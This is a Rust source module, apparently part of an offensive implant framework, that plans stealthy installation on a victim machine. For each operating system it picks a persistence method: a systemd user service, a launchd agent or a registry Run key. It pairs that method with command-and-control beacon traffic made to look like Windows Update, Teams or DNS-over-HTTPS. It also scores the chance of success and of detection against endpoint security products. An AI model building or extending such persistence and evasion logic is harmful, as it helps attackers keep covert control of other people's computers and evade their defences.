//! Stealth Installation Planner - minimal compile-safe version

use crate::features::vector::EnvironmentFeatures;
use crate::ai::decisions::C2Profile;
use crate::brain::kernel::KernelMap;
use crate::brain::hardware::HardwareProfile;
use crate::brain::edr::EDRDetectionSurface;
use crate::brain::beacon::BeaconPlan;
use crate::brain::language::LanguageMatrix;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct InstallPlan {
    pub primary_vector: InstallVector,
    pub fallback_vectors: Vec<InstallVector>,
    pub success_probability: f32,
    pub risk_score: f32,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct InstallVector {
    pub id: String,
    pub method: String,
    pub platform: Vec<u8>,
    pub requires_admin: bool,
    pub requires_kernel: bool,
    pub beacon_profile: C2Profile,
    pub success_base: f32,
    pub detection_base: f32,
    pub noise: String,
    pub persistence: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TargetType {
    pub os_filter: Option<u8>,
    pub admin_required: Option<bool>,
    pub kernel_required: Option<bool>,
}

pub struct InstallPlanner {
    adjustments: HashMap<(String, u8), f32>,
}

impl InstallPlanner {
    pub fn new() -> Self {
        Self { adjustments: HashMap::new() }
    }

    pub fn plan(
        &self,
        env: &EnvironmentFeatures,
        _kernel: &crate::brain::kernel::KernelMap,
        _hardware: &crate::brain::hardware::HardwareProfile,
        edr: &EDRDetectionSurface,
        beacon: &BeaconPlan,
        _lang: &LanguageMatrix,
    ) -> crate::brain::install::InstallPlan {
        let primary = self.select_vector(env, TargetType {
            os_filter: Some(env.os_type),
            admin_required: Some(env.admin_privileges == 1),
            kernel_required: Some(false),
        });

        let success = self.adjust_score(&primary, env, edr);
        let risk = self.adjust_detection(&primary, env, edr);

        crate::brain::install::InstallPlan {
            primary_vector: primary,
            fallback_vectors: vec![],
            success_probability: success,
            risk_score: risk,
        }
    }

    pub fn select_vector(&self, env: &EnvironmentFeatures, target: TargetType) -> InstallVector {
        // Simple heuristic selection
        if env.os_type == 1 || env.os_type == 4 { // Linux
            InstallVector {
                id: "systemd_user".into(),
                method: "systemd_user_service".into(),
                platform: vec![1, 4],
                requires_admin: false,
                requires_kernel: false,
                beacon_profile: C2Profile::WindowsUpdateMimic,
                success_base: 0.85,
                detection_base: 0.12,
                noise: "silent".into(),
                persistence: "boot".into(),
            }
        } else if env.os_type == 2 || env.os_type == 5 { // macOS
            InstallVector {
                id: "launchd_agent".into(),
                method: "launchd_agent".into(),
                platform: vec![2, 5],
                requires_admin: false,
                requires_kernel: false,
                beacon_profile: C2Profile::DnsOverHttps,
                success_base: 0.80,
                detection_base: 0.40,
                noise: "silent".into(),
                persistence: "boot".into(),
            }
        } else { // Windows
            InstallVector {
                id: "registry_run".into(),
                method: "registry_run".into(),
                platform: vec![0, 3],
                requires_admin: false,
                requires_kernel: false,
                beacon_profile: C2Profile::TeamsMimic,
                success_base: 0.85,
                detection_base: 0.55,
                noise: "medium".into(),
                persistence: "boot".into(),
            }
        }
    }

    fn adjust_score(&self, v: &InstallVector, env: &EnvironmentFeatures, _edr: &EDRDetectionSurface) -> f32 {
        let mut s = v.success_base;
        if env.admin_privileges == 1 && v.requires_admin { s -= 0.05; }
        if env.edr_has_kernel_driver == 1 { s -= 0.05; }
        if env.edr_memory_scan == 1 { s -= 0.05; }
        s.clamp(0.01, 0.99)
    }

    fn adjust_detection(&self, v: &InstallVector, env: &EnvironmentFeatures, _edr: &EDRDetectionSurface) -> f32 {
        let mut r = v.detection_base;
        if env.edr_vendor != 0 { r *= 1.2; }
        r.clamp(0.01, 0.99)
    }
}

impl Default for InstallPlanner {
    fn default() -> Self { Self::new() }
}

pub fn new() -> InstallPlanner {
    InstallPlanner::new()
}